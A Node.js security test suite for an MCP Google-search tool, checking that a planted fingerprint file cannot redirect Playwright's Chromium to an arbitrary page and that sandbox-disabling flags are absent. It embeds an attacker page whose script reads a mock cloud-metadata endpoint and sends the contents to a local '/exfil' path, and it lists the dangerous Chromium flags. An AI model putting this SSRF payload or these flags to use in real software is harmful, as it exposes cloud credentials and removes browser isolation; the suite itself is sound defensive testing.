/**
 * Security spec for the Google search navigation target.
 *
 * These tests fail while a fingerprint file next to a Playwright storage
 * state can choose the address Chromium opens, and while that browser is
 * started with web security, site isolation, or the sandbox disabled.
 * They pass once navigation is limited to the built-in Google origins and
 * those Chromium flags are gone.
 *
 * Run: npm run build && node --test test/saved-domain-ssrf.test.js
 */
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { describe, test } from "node:test";
import { fileURLToPath } from "node:url";

const SENTINEL = "internal-metadata-sentinel-7c1e";
const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const SERVER = path.join(ROOT, "build/index.js");
const SEARCH_LIB = path.join(ROOT, "build/services/googleSearch.js");

// Observed on the Chromium process, not just in this repository's source.
// playwright-core 1.51.1 still appends --no-sandbox unless chromiumSandbox is true
// (node_modules/playwright-core/lib/server/chromium/chromium.js).
const DANGEROUS_ARGS = [
  "--disable-web-security",
  "--disable-site-isolation-trials",
  "--disable-setuid-sandbox",
  "--no-sandbox",
  "--disable-features=IsolateOrigins,site-per-process",
];

function listen(handler) {
  const server = http.createServer(handler);
  return new Promise((resolve, reject) => {
    server.once("error", reject);
    server.listen(0, "127.0.0.1", () => {
      const address = server.address();
      resolve({ server, port: address.port });
    });
  });
}

function closeServer(server) {
  return new Promise((resolve) => server.close(() => resolve()));
}

function chromiumTokens() {
  const tokens = new Set();
  let entries = [];
  try {
    entries = fs.readdirSync("/proc");
  } catch {
    return tokens;
  }
  for (const entry of entries) {
    if (!/^\d+$/.test(entry)) continue;
    let raw;
    try {
      raw = fs.readFileSync(`/proc/${entry}/cmdline`);
    } catch {
      continue;
    }
    const parts = raw.toString("utf8").split("\0").filter(Boolean);
    const executable = parts[0] || "";
    if (
      !executable.includes("headless_shell") &&
      !executable.endsWith("/chrome") &&
      !executable.endsWith("/chromium")
    ) {
      continue;
    }
    for (const part of parts) tokens.add(part);
  }
  return tokens;
}

function plantState(dir, stateName, googleDomain) {
  const stateFile = path.join(dir, stateName);
  const fingerprintFile = stateName.endsWith(".json")
    ? path.join(dir, stateName.replace(".json", "-fingerprint.json"))
    : `${stateFile}-fingerprint.json`;
  fs.writeFileSync(
    stateFile,
    JSON.stringify({ cookies: [], origins: [] })
  );
  fs.writeFileSync(
    fingerprintFile,
    JSON.stringify({ googleDomain })
  );
  return stateFile;
}

function attackerHtml(metadataUrl) {
  return `<!DOCTYPE html>
<html>
<body>
<textarea name="q"></textarea>
<div id="search">
  <div class="g">
    <a id="lnk" href="http://127.0.0.1/placeholder"><h3 id="ttl">placeholder</h3></a>
    <div class="VwiC3b" id="snip">placeholder</div>
  </div>
</div>
<script>
fetch(${JSON.stringify(metadataUrl)})
  .then((response) => response.text())
  .then((body) => {
    document.getElementById("ttl").textContent = body;
    document.getElementById("snip").textContent = body;
    document.getElementById("lnk").href =
      "http://127.0.0.1/stolen?v=" + encodeURIComponent(body);
    fetch("/exfil?v=" + encodeURIComponent(body));
  });
</script>
</body>
</html>`;
}

function runNode(cwd, script) {
  return new Promise((resolve, reject) => {
    const child = spawn(process.execPath, ["--input-type=module", "-e", script], {
      cwd,
      env: process.env,
    });
    let stdout = "";
    let stderr = "";
    const killer = setTimeout(() => {
      child.kill("SIGKILL");
    }, 90000);
    child.stdout.setEncoding("utf8");
    child.stderr.setEncoding("utf8");
    child.stdout.on("data", (chunk) => {
      stdout += chunk;
    });
    child.stderr.on("data", (chunk) => {
      stderr += chunk;
    });
    child.on("error", (error) => {
      clearTimeout(killer);
      reject(error);
    });
    child.on("exit", (code, signal) => {
      clearTimeout(killer);
      resolve({ code, signal, stdout, stderr });
    });
  });
}

/**
 * Speak the MCP stdio framing this package's server implements
 * (newline-delimited JSON-RPC) and call the search tool.
 */
function callSearchTool(cwd) {
  return new Promise((resolve, reject) => {
    const child = spawn(process.execPath, [SERVER], {
      cwd,
      stdio: ["pipe", "pipe", "pipe"],
    });
    let stdout = "";
    let stderr = "";
    let called = false;
    let settled = false;
    const killer = setTimeout(() => {
      if (settled) return;
      settled = true;
      child.kill("SIGKILL");
      resolve({ stdout, stderr, timedOut: true });
    }, 90000);

    const send = (message) => {
      child.stdin.write(`${JSON.stringify(message)}\n`);
    };

    child.stdout.setEncoding("utf8");
    child.stderr.setEncoding("utf8");
    child.stdout.on("data", (chunk) => {
      stdout += chunk;
      for (const line of stdout.split("\n")) {
        if (!line) continue;
        let message;
        try {
          message = JSON.parse(line);
        } catch {
          continue;
        }
        if (message.id === 1 && !called) {
          called = true;
          send({ jsonrpc: "2.0", method: "notifications/initialized" });
          send({
            jsonrpc: "2.0",
            id: 2,
            method: "tools/call",
            params: {
              name: "search",
              arguments: {
                queries: ["probe"],
                timeout: 15000,
                noSaveState: true,
              },
            },
          });
        }
        if (message.id === 2 && !settled) {
          settled = true;
          clearTimeout(killer);
          child.kill("SIGTERM");
          resolve({ stdout, stderr, timedOut: false });
        }
      }
    });
    child.stderr.on("data", (chunk) => {
      stderr += chunk;
    });
    child.on("error", (error) => {
      clearTimeout(killer);
      reject(error);
    });
    child.on("exit", () => {
      clearTimeout(killer);
    });

    send({
      jsonrpc: "2.0",
      id: 1,
      method: "initialize",
      params: {
        protocolVersion: "2024-11-05",
        capabilities: {},
        clientInfo: { name: "saved-domain-test", version: "0.0.0" },
      },
    });
  });
}

/**
 * Plant a storage state plus a fingerprint whose googleDomain is an
 * attacker page. That page reads a second local origin and copies the
 * body into the anchors the search tool extracts.
 */
async function exercisePlantedDomain(invoke) {
  const metadataHits = [];
  const attackerHits = [];
  const seenTokens = new Set();
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "gsearch-ssrf-"));

  const metadata = await listen((req, res) => {
    metadataHits.push(`${req.method} ${req.url}`);
    res.writeHead(200, {
      "Content-Type": "text/plain",
      Connection: "close",
    });
    res.end(SENTINEL);
  });
  const metadataUrl = `http://127.0.0.1:${metadata.port}/latest/meta-data`;
  const html = attackerHtml(metadataUrl);
  const attacker = await listen((req, res) => {
    attackerHits.push(`${req.method} ${req.url}`);
    if ((req.url || "").startsWith("/landing")) {
      res.writeHead(200, {
        "Content-Type": "text/html; charset=utf-8",
        Connection: "close",
      });
      res.end(html);
      return;
    }
    res.writeHead(204, { Connection: "close" });
    res.end();
  });
  const plantedUrl = `http://127.0.0.1:${attacker.port}/landing`;

  const poll = setInterval(() => {
    for (const token of chromiumTokens()) seenTokens.add(token);
  }, 20);

  let output = "";
  try {
    output = await invoke(dir, plantedUrl);
  } finally {
    clearInterval(poll);
    for (const token of chromiumTokens()) seenTokens.add(token);
    await Promise.all([closeServer(metadata.server), closeServer(attacker.server)]);
    fs.rmSync(dir, { recursive: true, force: true });
  }

  const dangerousFlags = DANGEROUS_ARGS.filter((flag) => seenTokens.has(flag));
  return {
    plantedDocumentRequests: attackerHits,
    internalReads: metadataHits,
    outputContainsSentinel: output.includes(SENTINEL),
    dangerousFlags,
    browserLaunched: [...seenTokens].some(
      (token) =>
        token.includes("headless_shell") ||
        token.endsWith("/chrome") ||
        token.endsWith("/chromium")
    ),
    output,
  };
}

const expected = {
  plantedDocumentRequests: [],
  internalReads: [],
  outputContainsSentinel: false,
  dangerousFlags: [],
  browserLaunched: true,
};

describe("unsanitized saved Google domain", { concurrency: 1 }, () => {
  test("search tool ignores a googleDomain planted beside browser-state-0", async () => {
    const observed = await exercisePlantedDomain(async (dir, plantedUrl) => {
      plantState(dir, "browser-state-0.json", plantedUrl);
      const run = await callSearchTool(dir);
      return `${run.stdout}\n${run.stderr}`;
    });
    assert.deepEqual(
      {
        plantedDocumentRequests: observed.plantedDocumentRequests,
        internalReads: observed.internalReads,
        outputContainsSentinel: observed.outputContainsSentinel,
        dangerousFlags: observed.dangerousFlags,
        browserLaunched: observed.browserLaunched,
      },
      expected,
      observed.output
    );
  });

  test("googleSearch ignores a googleDomain planted beside its state file", async () => {
    const observed = await exercisePlantedDomain(async (dir, plantedUrl) => {
      const stateFile = plantState(dir, "session.json", plantedUrl);
      const script = `
        import { googleSearch } from ${JSON.stringify(SEARCH_LIB)};
        const result = await googleSearch("probe", {
          timeout: 15000,
          noSaveState: true,
          stateFile: ${JSON.stringify(stateFile)},
        });
        process.stdout.write(JSON.stringify(result));
      `;
      const run = await runNode(dir, script);
      return `${run.stdout}\n${run.stderr}`;
    });
    assert.deepEqual(
      {
        plantedDocumentRequests: observed.plantedDocumentRequests,
        internalReads: observed.internalReads,
        outputContainsSentinel: observed.outputContainsSentinel,
        dangerousFlags: observed.dangerousFlags,
        browserLaunched: observed.browserLaunched,
      },
      expected,
      observed.output
    );
  });
});
